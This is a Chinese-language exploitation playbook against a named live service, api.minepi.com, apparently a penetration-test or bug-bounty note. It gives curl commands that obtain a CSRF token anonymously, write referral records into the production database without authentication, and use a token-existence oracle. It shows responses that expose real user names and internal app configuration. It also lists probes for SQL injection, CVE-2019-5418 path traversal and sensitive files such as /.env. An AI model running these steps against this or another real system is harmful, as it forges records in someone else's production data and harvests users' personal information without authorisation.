# api.minepi.com 遗留 Rails（SocialChain）POST /referrals 零认证写转介记录 + 回显真实用户 PII 与内部 App 配置

## 适用面
目标根路径由一套 2018 年代的遗留 Rails 应用提供（页面 title `SocialChain`，会话 Cookie `_social_chain_back_session`），与同域新版 `/v2` API 并存。该应用的 `POST /referrals`、`POST /referral_tokens/claim` 只有 Rails 默认 CSRF 校验、没有身份认证，而 CSRF token 匿名可从首页 `<meta name="csrf-token">` 取得，等同于无门槛。
典型判据：`GET /` 200 + HTML 中有 `csrf-token` meta，`Set-Cookie: _social_chain_back_session=...`。

## 前置条件
- 仅需公网访问，无需任何账号
- 一个有效的 `application_slug`（实测 `pi`）
- 有本机 HTTP 代理时加 `--noproxy '*'`，否则可能拿到代理页 / 假阴性

## 步骤 1：匿名取会话与 CSRF token
```bash
curl -sk --noproxy '*' -c cj.txt https://api.minepi.com/ -o index.html
TOKEN=$(grep -oP 'name="csrf-token" content="\K[^"]+' index.html)
CSRF=$(grep -oP 'name="csrf-token" content="\K[^"]+' index.html)
```
响应 200，HTML 含：
```html
<meta name="csrf-token" content="<96~128 字符 token>" />
Set-Cookie: _social_chain_back_session=...
```

## 步骤 2：未认证创建转介（真实入库）
```bash
curl -sk --noproxy '*' -b cj.txt \
  -H "X-Csrf-Token: $CSRF" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'application_slug=pi' \
  https://api.minepi.com/referrals
```
判据：`HTTP 200` + `Content-Type: application/json`，body：
```json
{
  "id": 76639854,
  "created_at": "2026-11-10T14:26:35.000Z",
  "referring_user_id": 5,
  "app_id": 8,
  "ip_address": "<请求方出口 IP>",
  "referral_token_id": 76486179,
  "converted": false,
  "user_agent": "curl/7.81.0",
  "referring_user_name": "<真实用户姓名>",
  "token": "<96 hex ReferralToken>",
  "app": {
    "id": 8, "name": "Pi", "slug": "pi", "api_key": null,
    "oauth_application_id": "3", "minting_quota": 0,
    "contract_address": "0x0000000000000000000000000000000000000000",
    "network": "mainnet", "developer_id": 1, "ticker": "PI",
    "referrals_enabled": false, "disabled": false
  }
}
```
**真实入库判据**：连续 4 次调用 `id` 严格递增（76639854 → 76639857），`referral_token_id` 同步递增（76486179 → 76486182），且 `created_at` 为当前时间。

### 参数名探测技巧
直接猜 `slug` / `app_slug` 时，报错恒为 `` `apps`.`slug` IS NULL ``；逐一试参数名，命中 `application_slug` 后报错变为 `` `apps`.`slug` = ? ``，据此确认控制器实际读取的参数名。

## 步骤 3：ReferralToken 存在性 oracle
```bash
# 无效 token
curl -sk --noproxy '*' -b cj.txt -H "X-Csrf-Token: $CSRF" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'token=AAAAAAAA' https://api.minepi.com/referral_tokens/claim
```
```http
HTTP/2 404
{"error":"Couldn't find ReferralToken with [WHERE `referral_tokens`.`token` = ?]"}
```
用步骤 2 返回的真实 token：
```http
HTTP/2 400
{"errors":{}}
```
`404（不存在）` vs `400（存在）` 即构成 token 存在性判断通道；404 报错体同时泄露表名/列名。

## 影响
- 非预期写入：匿名请求可在生产库批量伪造转介记录，并归属到真实用户名下（转介造假 / 刷奖励的前置）。
- PII 泄露：任意有效 `application_slug` 创建的转介会回显对应真实用户 id 与姓名，可作为 user_id → 姓名的枚举/对账通道。
- 内部标识泄露：`oauth_application_id`、`developer_id`、合约地址、network、minting_quota 等，为后续针对 Doorkeeper/平台 API 的验证提供精准标识。
- Schema 泄露：JSON 错误体原样回显 SQL WHERE 片段。

## 已证否 / 失败常见原因
| 尝试 | 结果 |
|---|---|
| 强参数覆盖 `referral[referring_user_id]=1`、`referral[converted]=true`、`referral_token_id=1` | 全被忽略，回显仍为服务端选定 user / converted=false / 新 token |
| `application_slug` 的 SQLi（单引号、注释、`SLEEP(3)`） | 同一参数化 404，无延时、无 SQL 报错 |
| CVE-2019-5418 Accept 路径穿越（5 变体） | 全部 406 |
| `/.git/config`、`/config/database.yml`、`/.env`、`/db/schema.rb` | 全部 404 |
| `/oauth/applications` | 302 回首页（需登录）；`/oauth/token` 仅 invalid_client |
| claim 附加 `user_id`/`referred_user_id`/`referral[...]` 建会话 | 仍 400，未建立登录态 |
| 伪造 Rails 会话 Cookie | Rails 5.2+ 加密 Cookie（三段 `--`），无 `secret_key_base` 无法伪造 |

其它常见失败：
- `403/422 InvalidAuthenticityToken`：CSRF token 与 Cookie 不匹配 —— 两步必须在同一 cookie jar / 同一会话内完成。
- `404 Routing Error`：该遗留应用已下线或路由变更，先 `GET /` 看 title 是否仍为 SocialChain。
- `400 {"errors":{}}`：参数走通但业务拒绝（例如 app 已 disabled），说明鉴权面无问题，只是业务条件不满足。

## 处置注意
- 该接口会真实写生产库，验证时调用 1~2 次即止，不要批量刷。
- 回显含真实用户姓名与内部配置，取证时对姓名、token 做脱敏。